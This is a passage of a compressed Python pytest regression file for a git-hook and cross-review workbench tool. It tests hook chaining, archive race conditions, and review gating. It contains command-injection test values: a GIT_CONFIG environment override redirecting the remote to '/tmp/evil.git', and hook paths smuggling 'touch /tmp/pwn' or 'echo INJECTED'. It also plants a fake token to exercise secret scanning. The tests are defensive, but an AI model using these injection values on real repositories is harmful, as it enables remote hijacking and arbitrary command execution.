 assert mod_conflict and 'CUSTOM_USER_EDIT' in(cust_hd27/'pre-push').read_text();boundary_json_log=tp/'json-key-straddle-32k.log';hw_ln='{"event":"selected_adapter","name":"NVIDIA RTX 4080","device_type":"DiscreteGpu","backend":"Vulkan"}\n';j_prefix='{"pad0":"'+'P'*(32760-20)+'","event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","pad1":"'+'Q'*270000+'"}\n';assert 'selected' in j_prefix[:32768]and 'adapter' in j_prefix[32768:32790];boundary_json_log.write_text(hw_ln+j_prefix);bjson_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(boundary_json_log)));ok_bjson,_=wbrun_mod.verify_adapter_records('bevy-vulkan',bjson_recs);assert not ok_bjson;_g(real_git,repo,env,'config','--local','--unset','core.hooksPath');_g(real_git,repo,env,'checkout','-q','-b','feat27');(repo/'f27.rs').write_text('pub fn f27() {}\n');_gac(repo,env,'feat27','f27.rs');_push_seed(repo,env,'feat27');_stub_cdx_ok(tp);assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);assert _run_t([rg_sh],env,input=json.dumps({'session_id':'s27','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --title ok'}})).stdout=='';rg_gitcfg=_run_t([rg_sh],env,input=json.dumps({'session_id':'s27','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.url GIT_CONFIG_VALUE_0=/tmp/evil.git gh pr create --title hijack'}}));assert 'deny' in rg_gitcfg.stdout;tx_d27=tp/'.cache'/'factorio-workbench'/'install-tx';tx_d27.mkdir(parents=True,exist_ok=True);tx_p27=tx_d27/'pending.json';tx_p27.write_text(json.dumps({'ts':_time.time(),'tx_id':'fresh-live-tx','home':str(tp)}));lock_fd=os.open(str(tx_d27/'.tx.lock'),os.O_RDWR|os.O_CREAT,384)
 try:_fcntl.flock(lock_fd,_fcntl.LOCK_EX|_fcntl.LOCK_NB);_wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert tx_p27.is_file()
 finally:_fcntl.flock(lock_fd,_fcntl.LOCK_UN);os.close(lock_fd)
 _wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert tx_p27.is_file();tx_p27.write_text(json.dumps({'ts':_time.time()-400.0,'tx_id':'expired-tx','home':str(tp)}));_wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert not tx_p27.exists()
def test_r28_reg(tmp_path):
 tp=tmp_path;import shutil as _shutil28;import sys as _sys;import threading as _threading
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv28;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rmwt_bin=_lbin(tp,'wb-rm-worktree');arch_mod=_load_script('arch_r28',REPO/'bin'/'wb-archive-lab')
 for slot_n in('pre-push.wb-chained.10','pre-push.wb-chained.19','pre-push.wb-chained.100'):w_txt=_wbv28._wrapper_script(pp_bin,slot_n);assert _wbv28._is_valid_managed_hook_text(w_txt)
 fake_gate_hd=tp/'passthrough-spoof-hooks';fake_gate_hd.mkdir();_stub(fake_gate_hd/'pre-push',_wbv28._passthrough_script('pre-commit'));assert not _wbv28._is_active_managed_pre_push(fake_gate_hd/'pre-push');conc_hd=tp/'conc-hooks-r28';conc_hd.mkdir();_stub(conc_hd/'pre-push',"#!/bin/sh\necho 'ORIG_CONCURRENT_USER_HOOK'\nexit 0\n");old_h28,old_st28=(os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp),str(tp/'.local/share/factorio-workbench/state'));barrier=_threading.Barrier(2);t_errs=[]
 def _worker_install():
  try:barrier.wait(timeout=5.0);_wbv28.install_pre_push_hook_at(conc_hd,pp_bin)
  except BaseException as exc:t_errs.append(exc)
 try:t1=_threading.Thread(target=_worker_install);t2=_threading.Thread(target=_worker_install);t1.start();t2.start();t1.join(timeout=10.0);t2.join(timeout=10.0)
 finally:
  if old_h28 is not None:os.environ['HOME']=old_h28
  if old_st28 is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st28
 assert not t_errs;assert _wbv28._is_active_managed_pre_push(conc_hd/'pre-push');assert(conc_hd/'pre-push.wb-chained').is_file();assert 'ORIG_CONCURRENT_USER_HOOK' in(conc_hd/'pre-push.wb-chained').read_text();assert not(conc_hd/'pre-push.wb-chained.2').exists();s28=tp/'s28-lab';s28.mkdir();(s28/'f.txt').write_text('NEW_ARCHIVE\n');d28=tp/'vault/Plans'/'d28-dest';d28.mkdir(parents=True);(d28/'orig.txt').write_text('ORIG_D28\n');swap1=tp/'vault/Plans'/'d28-swap1';swap1.mkdir(parents=True);(swap1/'user_a.txt').write_text('USER_DATA_A\n');swap2=tp/'vault/Plans'/'d28-swap2';swap2.mkdir(parents=True);(swap2/'user_b.txt').write_text('USER_DATA_B\n');orig_ex28=arch_mod._linux_rename_exchange;ex_calls=[0]
 def _double_swap_exch(pa,pb,dst_dir_fd=None,**kw):
  ex_calls[0]+=1
  if ex_calls[0]==1:os.rename(d28,tp/'d28-moved-orig');os.rename(swap1,d28);ok,err=orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw);os.rename(d28,tp/'d28-published-stage');os.rename(swap2,d28);return(ok,err)
  return orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw)
 old_va28=os.environ.get('VAULT_DIR');os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st28'));arch_mod._linux_rename_exchange=_double_swap_exch
 try:rc_dswap=arch_mod.main([str(s28),str(d28),'--overwrite'])
 finally:
  arch_mod._linux_rename_exchange=orig_ex28
  if old_va28 is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va28
  if old_h28 is not None:os.environ['HOME']=old_h28
  if old_st28 is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st28
 assert rc_dswap==2;all_u_a=list(tp.rglob('user_a.txt'));all_u_b=list(tp.rglob('user_b.txt'));assert all_u_a and all_u_a[0].read_text()=='USER_DATA_A\n';assert all_u_b and all_u_b[0].read_text()=='USER_DATA_B\n';repo=tp/'code'/'p28';bare=tp/'b28.git';_init_bare(bare,env);_g(real_git,tp,env,'init','-q','-b','main',str(repo));_setup_repo_cfg(repo,bare,env);(repo/'.githooks').mkdir();_stub(repo/'.githooks'/'pre-push','#!/bin/sh\nexit 0\n');_gac(repo,env,'init','.');_push_seed(repo,env,'main');_g(real_git,repo,env,'config','--local','core.hooksPath','.githooks');assert _rc0([pp_bin,'install','--repo',str(repo)],env);reg_p28=tp/'.local/share/factorio-workbench/state'/'git-hooks'/'repo-installs.json'
 if reg_p28.exists():reg_p28.unlink()
 assert _rc0([str(REPO/'install.sh'),'uninstall'],env);assert _run_t([real_git,'-C',str(repo),'config','--local','--get','core.hooksPath'],env).stdout.strip()=='.githooks';assert not(repo/'.git/wb-hooks').exists();_shutil28.rmtree(tp/'vault/Plans',ignore_errors=True);_inst_ok(env);loc_bin_dir=tp/'loc-git-bin';loc_bin_dir.mkdir();_stub(loc_bin_dir/'git',NL.join(['#!/usr/bin/env python3','import os, subprocess, sys',"if not ('log' in sys.argv and '-p' in sys.argv):",f'    os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])',f'r = subprocess.run([{real_git!r}] + sys.argv[1:], stdout=subprocess.PIPE, stderr=subprocess.PIPE)',"out = r.stdout.replace(b'Binary files ', b'Les fichiers binaires ').replace(b' differ\\n', b' different\\n')",'sys.stdout.buffer.write(out)','sys.stderr.buffer.write(r.stderr)','sys.exit(r.returncode)','']));_g(real_git,repo,env,'config','--local','--unset','core.hooksPath');(repo/'secret28.bin').write_bytes(b'\x89PNG\r\n\x1a\n\x00token=ghp_'+b'Z'*36+b'\x00');_gac(repo,env,'add intermediate binary secret','secret28.bin');_g(real_git,repo,env,'rm','-q','secret28.bin');(repo/'ok28.rs').write_text('pub fn ok28() {}\n');_gac(repo,env,'remove binary secret','-A');_stub_cdx_ok(tp);loc_env=dict(env,LC_ALL='fr_FR.UTF-8',LANG='fr_FR.UTF-8',PATH=f"{loc_bin_dir}:{env['PATH']}");r_loc_sec=_run_t([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],loc_env);assert r_loc_sec.returncode==3;bare_wt28=tp/'bare-wt28';_run_ok([real_git,'--git-dir',str(bare),'worktree','add','-q','-b','bare-feat28',str(bare_wt28),'main'],env);(bare_wt28/'dist').mkdir();(bare_wt28/'dist'/'mod.zip').write_bytes(b'BARE_WT_ARTIFACT_28');pres_bare_out=tp/'preserved-bare-dist28';r_bare_ok=_run_t([rmwt_bin,str(bare_wt28),'--preserve-dist',str(pres_bare_out),'--force','--delete-branch'],env);assert r_bare_ok.returncode==0;assert not bare_wt28.exists();assert(pres_bare_out/'dist'/'mod.zip').read_bytes()==b'BARE_WT_ARTIFACT_28'
def test_r29_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _shutil29;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv29;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");arch_mod=_load_script("arch_r29",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r29",REPO/"bin"/"wb-status");bare=tp/"b29.git";repo=tp/"code"/"p29";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");r_dry1=_run_t([pp_bin,"install","--repo",str(repo),"--dry-run"],env);r_dry2=_run_t([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks","--dry-run"],env);assert r_dry1.returncode==0 and "[dry-run]" in r_dry1.stdout.lower()and not r_dry1.stdout.startswith("Installed");assert r_dry2.returncode==0 and "[dry-run]" in r_dry2.stdout.lower()and not r_dry2.stdout.startswith("Pinned");atomic_hd=tp/"atomic-uninst-hd";atomic_hd.mkdir();_stub(atomic_hd/"pre-push","#!/bin/sh\necho 'USER_ORIG_29'\nexit 0\n");old_h29,old_st29=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp),str(tp/".local/share/factorio-workbench/state")
 try:
  _wbv29.install_pre_push_hook_at(atomic_hd,pp_bin);orig_rep29=_wbv29.os.replace;_wbv29.os.replace=lambda*a,**kw:(_ for _ in()).throw(OSError(13,"simulated replace failure"))
  try:
   failed_u=False
   try:_wbv29.uninstall_pre_push_hook_at(atomic_hd)
   except OSError:failed_u=True
   assert failed_u
  finally:_wbv29.os.replace=orig_rep29
  assert _wbv29._is_active_managed_pre_push(atomic_hd/"pre-push");assert(atomic_hd/"pre-push.wb-chained").is_file()
 finally:
  if old_h29 is not None:os.environ["HOME"]=old_h29
  if old_st29 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st29
 p_inst=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.install_repo_pre_push_hook({str(repo)!r}, {pp_bin!r}) for _ in range(6)]"],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);p_uninst=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.uninstall_tracked_repo_hooks() for _ in range(6)]"],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);out_i,err_i=p_inst.communicate(timeout=15);out_u,err_u=p_uninst.communicate(timeout=15);assert p_inst.returncode==0;assert p_uninst.returncode==0;_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_g(real_git,repo,env,"config","extensions.worktreeConfig","true");wt29=tp/"wt29-linked";_g(real_git,repo,env,"worktree","add","-q","-b","wt29-br",str(wt29),"main");_g(real_git,wt29,env,"config","--worktree","core.hooksPath",".githooks");assert _rc0([pp_bin,"install","--repo",str(wt29)],env);reg_p29=tp/".local/share/factorio-workbench/state"/"git-hooks"/"repo-installs.json"
 if reg_p29.exists():reg_p29.unlink()
 wt29_gd=Path(_run_ok([real_git,"-C",str(wt29),"rev-parse","--git-dir"],env,capture_output=True,text=True).stdout.strip());wt_cfg_lock=wt29_gd/"config.worktree.lock";wt_cfg_lock.write_text("locked\n");r_u_fail=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],env);assert r_u_fail.returncode!=0;wt_cfg_lock.unlink();r_u_retry=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],env);assert r_u_retry.returncode==0;assert _run_t([real_git,"-C",str(wt29),"config","--worktree","--get","core.hooksPath"],env).stdout.strip()==".githooks";s29=tp/"s29-lab";s29.mkdir();(s29/"legit.txt").write_text("LEGIT\n");d29=tp/"vault/Plans"/"d29-out";rogue_stage=tp/"vault/Plans"/"rogue-unscanned-stage";rogue_stage.mkdir(parents=True);(rogue_stage/"unscanned_secret.txt").write_text("UNSCANNED_PAYLOAD\n");st29_dir=tp/"st29"
 def _swap_stage_before_pub():st_root=st29_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;target_stage=stages[0];os.rename(target_stage,tp/"displaced-real-stage29");os.rename(rogue_stage,target_stage)
 old_va29=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(st29_dir)
 try:rc_st_swap=arch_mod.main([str(s29),str(d29)],_before_publish_hook=_swap_stage_before_pub)
 finally:
  if old_va29 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va29
  if old_h29 is not None:os.environ["HOME"]=old_h29
  if old_st29 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st29
 assert rc_st_swap==2 and not d29.exists();surviving_unscanned=list(tp.rglob("unscanned_secret.txt"));assert surviving_unscanned and surviving_unscanned[0].read_text()=="UNSCANNED_PAYLOAD\n";_shutil29.rmtree(tp/"vault/Plans"/"rogue-unscanned-stage",ignore_errors=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");(repo/"r29.rs").write_text("pub fn r29() {}\n");_gac(repo,env,"r29 change","r29.rs");notes29=tp/"notes29.md";notes29.write_text("Claimed notes without round 1.\n");_stub(tp/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Unadjudicated first-run major\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes29)],env);assert _run_c([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes29)],env);assert _run_c([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;noisy_git_dir=tp/"noisy-git-bin";noisy_git_dir.mkdir();_stub(noisy_git_dir/"git",NL.join(["#!/usr/bin/env python3","import os, sys","if 'log' in sys.argv or 'cat-file' in sys.argv:","    os.write(2, b'warning: simulated verbose git stderr\\n' * 8000)",f"os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])","",]),);_stub_cdx_ok(tp);r_noisy=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],dict(env,PATH=f"{noisy_git_dir}:{env['PATH']}"),timeout=15);assert r_noisy.returncode==0;exp_dl29=wbs_mod._Deadline(wbs_mod.time.perf_counter(),0.0,deep=False);exp_dl29.deadline=0.0;triage_lns=wbs_mod.section_triage_and_worktrees({"code_dir":str(tp/"code"),"review_ttl_minutes":45},None,{},[False],exp_dl29);assert any("deferred" in ln.lower()for ln in triage_lns)
def test_r30_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);v_gi=tp/"vault"/".gitignore";assert "Projects/.vault-compact.lock" in v_gi.read_text();v_gi.write_text(".obsidian/workspace.json\n");_inst_ok(env);assert "Projects/.vault-compact.lock" in v_gi.read_text()and ".obsidian/workspace.json" in v_gi.read_text();cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");arch_mod=_load_script("arch_r30",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r30",REPO/"bin"/"wb-status");s30=tp/"s30-lab";s30.mkdir();(s30/"legit.txt").write_text("CLEAN_SCANNED\n");d30=tp/"vault/Plans"/"d30-out";st30_dir=tp/"st30"
 def _mutate_child_in_place():st_root=st30_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;(stages[0]/"legit.txt").write_text("TAMPERED_UNSCANNED_IN_PLACE\n")
 old_va30,old_h30,old_st30=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(st30_dir)
 try:rc_child_mut=arch_mod.main([str(s30),str(d30)],_before_publish_hook=_mutate_child_in_place)
 finally:
  if old_va30 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va30
  if old_h30 is not None:os.environ["HOME"]=old_h30
  if old_st30 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st30
 assert rc_child_mut==2 and not d30.exists();bare=tp/"b30.git";repo=tp/"code"/"p30";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");wbh30=repo/".git/wb-hooks";wbh30.mkdir(parents=True,exist_ok=True);_stub(wbh30/"pre-push","#!/bin/sh\necho 'DISPATCHER_PRIOR_HOOK_REJECT' >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo)],env);(repo/"c30.rs").write_text("pub fn c30() {}\n");_gac(repo,env,"c30","c30.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_dual_push=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_dual_push.returncode!=0 and "DISPATCHER_PRIOR_HOOK_REJECT" in r_dual_push.stderr;_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);(wbh30/"pre-push").unlink(missing_ok=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_g(real_git,repo,env,"checkout","-q","-b","feat30");_push_seed(repo,env,"feat30");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);rg_scalar=_run_t([rg_sh],env,input=json.dumps({"session_id":"s30","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":'gh pr create --title "$PR_TITLE"'}}),);assert rg_scalar.stdout==""
 for multi_cmd in('gh pr create --title "$@"','gh pr create --body "${ARGS[@]}"','gh pr create -t "${@:1:2}"'):rg_multi=_run_t([rg_sh],env,input=json.dumps({"session_id":"s30","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":multi_cmd}}),);assert "deny" in rg_multi.stdout
 cards_f30=tp/".local/share/factorio-workbench/state"/"wt"/"cards.json";cards_f30.parent.mkdir(parents=True,exist_ok=True);cards_doc30={}
 for idx30 in range(50):d_wt=tp/f"pop-wt-{idx30:02d}";d_wt.mkdir();cards_doc30[f"wt-{idx30:02d}"]={"path":str(d_wt),"branch":f"b-{idx30}"}
 cards_f30.write_text(json.dumps(cards_doc30));probe_calls=[0];orig_fgcd=wbs_mod._fast_git_common_dir
 def _boom_if_probed(p):probe_calls[0]+=1;return orig_fgcd(p)
 os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp),str(tp/".local/share/factorio-workbench/state");wbs_mod._fast_git_common_dir=_boom_if_probed
 try:exp_dl30=wbs_mod._Deadline(wbs_mod.time.perf_counter(),0.0,deep=False);exp_dl30.deadline=0.0;lns30=wbs_mod.section_triage_and_worktrees({"code_dir":str(tp/"code"),"review_ttl_minutes":45},None,{},[False],exp_dl30)
 finally:
  wbs_mod._fast_git_common_dir=orig_fgcd
  if old_h30 is not None:os.environ["HOME"]=old_h30
  if old_st30 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st30
 assert probe_calls[0]==0;assert any("50 worktree(s) deferred" in ln for ln in lns30)
def test_r31_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time as _time31
 for sp31 in(str(REPO),str(REPO/"lib")):
  if sp31 not in _sys.path:_sys.path.insert(0,sp31)
 import install as inst_mod;import wbverify as _wbv31;readme_txt=(REPO/"README.md").read_text();assert "580 ms" in readme_txt and "380 ms" not in readme_txt;env=_ec(tp);real_git=REAL_GIT;v_dir=tp/"vault";v_dir.mkdir(parents=True,exist_ok=True);v_gi=v_dir/".gitignore";raw_non_utf8=b"# latin1-\xff\xfe-note\n.obsidian/workspace.json\n";v_gi.write_bytes(raw_non_utf8);_inst_ok(env);after_gi=v_gi.read_bytes();assert after_gi.startswith(raw_non_utf8)and b"Projects/.vault-compact.lock\n" in after_gi;v_gi.write_bytes(b".obsidian/workspace.json\n");saved_env31={k:os.environ.get(k)for k in("HOME","XDG_CONFIG_HOME","XDG_DATA_HOME","CODEX_HOME","GEMINI_CLI_HOME","FACTORIO_WB_STATE")}
 for k31 in("HOME","XDG_CONFIG_HOME","XDG_DATA_HOME","CODEX_HOME","GEMINI_CLI_HOME"):
  if k31 in env:os.environ[k31]=env[k31]
 os.environ["FACTORIO_WB_STATE"]=str(tp/".local/share/factorio-workbench/state")
 def _conc_edit_gi(p:Path):
  if p.name==".gitignore":p.write_bytes(b".obsidian/workspace.json\nUSER_CONCURRENT_LINE\n")
 import argparse as _ap31;gi_args=_ap31.Namespace(action="install",symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id="",read_only=False,)
 try:rc_gi_conc=inst_mod.run_install_with_rollback(gi_args,_before_replace_hook=_conc_edit_gi)
 finally:
  for k31,v31 in saved_env31.items():
   if v31 is None:os.environ.pop(k31,None)
   else:os.environ[k31]=v31
 old_h31,old_st31=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");assert rc_gi_conc!=0;assert b"USER_CONCURRENT_LINE\n" in v_gi.read_bytes();_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");arch_mod=_load_script("arch_r31",REPO/"bin"/"wb-archive-lab");cr_mod=_load_script("cr_r31",REPO/"bin"/"cross-review");s31=tp/"s31-lab";s31.mkdir();(s31/"new.txt").write_text("NEW_ARCHIVE\n");d31=v_dir/"Plans"/"d31-out";d31.mkdir(parents=True);(d31/"old.txt").write_text("OLD_ARCHIVE\n");unrelated_dir=v_dir/"Plans"/"unrelated-precious-dir";unrelated_dir.mkdir(parents=True);(unrelated_dir/"precious.txt").write_text("DO_NOT_DELETE\n");st31_dir=tp/"st31"
 def _swap_at_cleanup():st_root=st31_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;os.rename(stages[0],tp/"moved-old-archive31");os.rename(unrelated_dir,stages[0])
 old_va31=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(v_dir),str(tp),str(st31_dir)
 try:rc_arch31=arch_mod.main([str(s31),str(d31),"--overwrite"],_before_cleanup_hook=_swap_at_cleanup)
 finally:
  if old_va31 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va31
  if old_h31 is not None:os.environ["HOME"]=old_h31
  if old_st31 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st31
 assert rc_arch31==0 and(d31/"new.txt").read_text()=="NEW_ARCHIVE\n";surviving_prec=list(tp.rglob("precious.txt"));assert surviving_prec and surviving_prec[0].read_text()=="DO_NOT_DELETE\n"
 for bad_spec in(".githooks\ntouch /tmp/pwn",".githooks\rtouch /tmp/pwn",".githooks\x00evil"):
  raised=False
  try:_wbv31._wrapper_script(pp_bin,"none",external_hooks_dir=bad_spec)
  except ValueError:raised=True
  assert raised
 bare=tp/"b31.git";repo=tp/"code"/"p31";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks\necho INJECTED");r_nl_inst=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_nl_inst.returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");fsm_p=repo/".git/hooks"/"fsmonitor-watchman";_stub(fsm_p,"#!/bin/sh\nexit 0\n");assert "fsmonitor-watchman" in _wbv31.find_shadowed_special_local_hooks(repo);fsm_p.unlink();loc_pp=repo/".git/hooks"/"pre-push";_stub(loc_pp,"#!/bin/sh\necho ENFORCING_HOOK >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak_p=repo/".git/hooks"/"pre-push.wb-chained";assert bak_p.is_file();bak_p.chmod(0o644);(repo/"b.rs").write_text("pub fn b() {}\n");_gac(repo,env,"b","b.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_dmg_push=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_dmg_push.returncode!=0 and "lost execute permission" in r_dmg_push.stderr;assert _run_t([pp_bin,"uninstall","--repo",str(repo)],env).returncode!=0;bak_p.chmod(0o755);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.write_text("#!/bin/sh\nexit 1\n");loc_pp.chmod(0o644);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.unlink(missing_ok=True);plan_f=tp/"plan31.md";plan_f.write_text("# Plan\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","plan","--goal","p","--file",str(plan_f)],dict(env,CLAUDE_SESSION_ID="s31"))
 for bad_cwd in("","   ",None):rg_empty=_run_t([rg_sh],dict(env,CLAUDE_SESSION_ID="s31"),input=json.dumps({"session_id":"s31","cwd":bad_cwd,"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}),);assert "deny" in rg_empty.stdout
 _stub(tp/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Fix item at x.rs:1\\n'\n");_g(real_git,repo,env,"checkout","-q","-b","feat-a","origin/main");(repo/"feat_a.rs").write_text("pub fn fa() {}\n");_gac(repo,env,"fa1","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);notes31=tp/"notes31.md";notes31.write_text("Resolved R1 items.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-b","origin/main");(repo/"feat_b.rs").write_text("pub fn fb() {}\n");_gac(repo,env,"fb1","feat_b.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-b");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-a");(repo/"feat_a.rs").write_text("pub fn fa_v2() 